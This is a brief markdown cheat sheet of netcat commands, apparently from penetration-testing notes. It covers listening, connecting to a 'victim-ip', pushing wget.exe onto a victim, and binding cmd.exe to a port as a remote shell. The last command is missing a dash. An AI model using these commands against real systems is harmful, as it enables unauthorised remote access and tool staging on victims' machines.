## Common commands
* Listen: `nc -nlvp 4444`
* Connect: `nc -nv victim-ip 4444`
* Listen to receive files: `nc -nlvp 4444 > wget.exe`
* Connect to send file: `nc -nv victim-ip 4444 < wget.exe`
* Listen and bind remote traffic to shell: `nc nlvp 4444 -e cmd.exe`